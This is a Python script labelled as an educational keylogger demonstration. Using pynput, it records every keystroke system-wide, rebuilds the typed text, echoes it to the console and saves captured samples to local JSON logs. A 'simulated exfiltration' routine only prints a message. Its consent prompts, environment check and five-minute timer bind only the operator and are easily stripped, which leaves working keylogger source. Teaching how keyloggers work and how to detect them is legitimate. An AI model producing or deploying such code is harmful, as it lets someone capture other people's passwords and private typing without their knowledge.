#!/usr/bin/env python3
"""
EDUCATIONAL KEYLOGGER DEMONSTRATION - FOR ACADEMIC USE ONLY
IMPROVED VERSION WITH ENHANCED FEATURES AND SAFETY MEASURES

WARNING: This tool is for cybersecurity education in controlled environments only.
Unauthorized use may violate laws and academic policies.
"""

import json
import threading
import time
import os
import hashlib
from datetime import datetime
from pynput import keyboard
import requests  # Only for educational demonstration

class EducationalKeylogger:
    def __init__(self):
        self.text = ""
        self.session_id = datetime.now().strftime("%Y%m%d_%H%M%S")
        self.keystroke_count = 0
        self.special_keys_count = 0
        self.start_time = datetime.now()
        
        # Educational settings - MODIFY FOR YOUR ACADEMIC USE
        self.time_interval = 15  # Reduced for safety
        self.max_session_duration = 300  # 5 minutes max
        self.is_running = True
        
        # Safety features
        self.ethical_warning_displayed = False
        self.academic_mode = True
        
        # Create educational log directory
        self.log_dir = "educational_logs"
        os.makedirs(self.log_dir, exist_ok=True)
        
        self.display_ethical_warning()

    def display_ethical_warning(self):
        """Enhanced ethical warnings and consent"""
        warning = """
        ⚠️  ACADEMIC CYBERSECURITY DEMONSTRATION TOOL ⚠️
        =============================================
        
        PURPOSE: Educational demonstration of keylogger capabilities
        FOR: Cybersecurity coursework and research ONLY
        
        🚨 STRICT USAGE REQUIREMENTS:
        • Use only in isolated virtual machines
        • Never deploy on real systems or networks
        • Obtain explicit written permission for testing
        • Follow your institution's ethics guidelines
        
        📚 EDUCATIONAL OBJECTIVES:
        • Understand keylogger mechanics
        • Learn detection and prevention methods
        • Study data exfiltration techniques
        • Develop defensive security skills
        
        ⚖️ LEGAL ACKNOWLEDGEMENT:
        By continuing, you confirm this is for:
        • Academic research with proper oversight
        • Controlled educational environment
        • Defensive cybersecurity learning
        
        Type 'ACADEMIC_RESEARCH' to proceed for educational purposes
        Type 'EXIT' to quit safely
        =============================================
        """
        print(warning)
        
        response = input("Confirmation: ").strip()
        if response != "ACADEMIC_RESEARCH":
            print("Exiting safely. Responsible choice!")
            exit(0)
        
        self.ethical_warning_displayed = True

    def enhanced_key_analysis(self, key):
        """Advanced key analysis for educational purposes"""
        key_data = {
            'timestamp': datetime.now().isoformat(),
            'key_raw': str(key),
            'key_type': type(key).__name__,
            'session_time': (datetime.now() - self.start_time).total_seconds()
        }
        
        # Categorize keys for educational analysis
        if hasattr(key, 'char'):
            key_data['category'] = 'character'
            key_data['value'] = key.char
        elif key == keyboard.Key.space:
            key_data['category'] = 'whitespace'
            key_data['value'] = ' '
        elif key == keyboard.Key.enter:
            key_data['category'] = 'control'
            key_data['value'] = 'ENTER'
        elif key == keyboard.Key.backspace:
            key_data['category'] = 'modification'
            key_data['value'] = 'BACKSPACE'
        elif key in [keyboard.Key.shift, keyboard.Key.ctrl, keyboard.Key.alt]:
            key_data['category'] = 'modifier'
            key_data['value'] = str(key).split('.')[-1].upper()
        else:
            key_data['category'] = 'special'
            key_data['value'] = str(key).split('.')[-1].upper()
        
        return key_data

    def behavioral_analysis(self):
        """Educational behavioral pattern analysis"""
        if self.keystroke_count > 0:
            typing_speed = self.keystroke_count / (datetime.now() - self.start_time).total_seconds() * 60
            special_ratio = self.special_keys_count / self.keystroke_count if self.keystroke_count > 0 else 0
            
            analysis = {
                'typing_speed_cpm': typing_speed,
                'special_key_ratio': special_ratio,
                'total_keystrokes': self.keystroke_count,
                'session_duration': (datetime.now() - self.start_time).total_seconds()
            }
            
            print(f"\n[EDU_ANALYSIS] Typing Speed: {typing_speed:.1f} CPM | "
                  f"Special Keys: {self.special_keys_count} | "
                  f"Session: {analysis['session_duration']:.1f}s")

    def save_educational_data(self):
        """Save data locally for academic analysis only"""
        if not self.text.strip():
            return
            
        log_data = {
            'session_id': self.session_id,
            'start_time': self.start_time.isoformat(),
            'end_time': datetime.now().isoformat(),
            'total_keystrokes': self.keystroke_count,
            'captured_data_hash': hashlib.md5(self.text.encode()).hexdigest(),  # For integrity
            'sample_data_preview': self.text[:100] + "..." if len(self.text) > 100 else self.text,
            'educational_notes': "This data is for academic analysis only"
        }
        
        filename = f"{self.log_dir}/session_{self.session_id}.json"
        with open(filename, 'w') as f:
            json.dump(log_data, f, indent=2)
        
        print(f"[EDU] Session data saved to: {filename}")

    def simulated_exfiltration_demo(self):
        """DEMONSTRATION ONLY: Show how data exfiltration works"""
        if not self.academic_mode:
            return
            
        demo_data = {
            'educational_demo': True,
            'timestamp': datetime.now().isoformat(),
            'message': 'This is a simulation of data exfiltration for educational purposes',
            'captured_sample': self.text[:50] + "..." if len(self.text) > 50 else self.text,
            'keystroke_count': self.keystroke_count
        }
        
        print(f"\n[EXFIL_DEMO] Simulated data transmission:")
        print(f"    Data: {demo_data['captured_sample']}")
        print(f"    This demonstrates how malware exfiltrates data")
        print(f"    In real malware, this would send to attacker's server")

    def on_press(self, key):
        """Enhanced key press handler with educational features"""
        if not self.is_running:
            return False

        self.keystroke_count += 1
        key_analysis = self.enhanced_key_analysis(key)
        
        # Enhanced key processing
        if key == keyboard.Key.enter:
            self.text += "\n"
            print("[ENTER]")
        elif key == keyboard.Key.tab:
            self.text += "\t"
            print("[TAB]")
        elif key == keyboard.Key.space:
            self.text += " "
            print("[SPACE]")
        elif key == keyboard.Key.backspace:
            if len(self.text) > 0:
                self.text = self.text[:-1]
            print("[BACKSPACE]")
        elif key == keyboard.Key.esc:
            print("\n[ESC] Session ending...")
            self.stop_logger()
            return False
        elif key in [keyboard.Key.shift, keyboard.Key.ctrl, keyboard.Key.alt]:
            self.special_keys_count += 1
            print(f"[{key_analysis['value']}]")  # Show modifier keys
        else:
            try:
                char = key.char
                self.text += char
                # Show characters for educational visibility
                if char.isalnum():
                    print(char, end='', flush=True)
                else:
                    print(f"[{char}]", end='', flush=True)
            except AttributeError:
                self.special_keys_count += 1
                special_key = str(key).split('.')[-1]
                self.text += f"[{special_key}]"
                print(f"[{special_key}]")

        # Periodic educational analysis
        if self.keystroke_count % 20 == 0:
            self.behavioral_analysis()

        return True

    def stop_logger(self):
        """Safely stop the keylogger"""
        self.is_running = False
        self.save_educational_data()
        self.generate_educational_report()

    def generate_educational_report(self):
        """Comprehensive educational report"""
        duration = (datetime.now() - self.start_time).total_seconds()
        
        report = f"""
        📊 EDUCATIONAL KEYLOGGER ANALYSIS REPORT
        =====================================
        Session ID: {self.session_id}
        Duration: {duration:.1f} seconds
        Total Keystrokes: {self.keystroke_count}
        Special Keys: {self.special_keys_count}
        
        🎯 LEARNING INSIGHTS:
        • Keyloggers capture all input, including passwords
        • Data can be processed locally or exfiltrated
        • Behavioral patterns reveal user habits
        • Detection requires monitoring for such activities
        
        🛡️ DEFENSIVE MEASURES DEMONSTRATED:
        • Antivirus/anti-malware software
        • Network monitoring for exfiltration
        • Behavioral analysis detection
        • User education and awareness
        
        📝 ACADEMIC NOTES:
        This demonstration shows why keyloggers are dangerous
        and how they can be detected and prevented.
        =====================================
        """
        print(report)

    def start_educational_session(self):
        """Start the enhanced educational session"""
        print(f"\n🎓 Starting Educational Keylogger Session")
        print(f"Session will auto-stop after {self.max_session_duration//60} minutes")
        print(f"Press ESC key to stop early\n")
        
        # Auto-stop timer for safety
        stop_timer = threading.Timer(self.max_session_duration, self.stop_logger)
        stop_timer.start()
        
        # Enhanced listener with better error handling
        try:
            with keyboard.Listener(on_press=self.on_press) as listener:
                # Educational demonstration timer
                demo_timer = threading.Timer(60, self.simulated_exfiltration_demo)
                demo_timer.start()
                
                listener.join()
                
        except Exception as e:
            print(f"Educational session error: {e}")
        finally:
            self.stop_logger()

def main():
    """Main function with academic verification"""
    # Academic environment check
    if not os.getenv('ACADEMIC_ENV'):
        print("⚠️  Set ACADEMIC_ENV=1 environment variable for safety")
        response = input("Type 'ACADEMIC_USE' to override (not recommended): ")
        if response != 'ACADEMIC_USE':
            print("Exiting for safety.")
            return
    
    # Initialize and start educational session
    edu_logger = EducationalKeylogger()
    edu_logger.start_educational_session()

if __name__ == "__main__":
    main()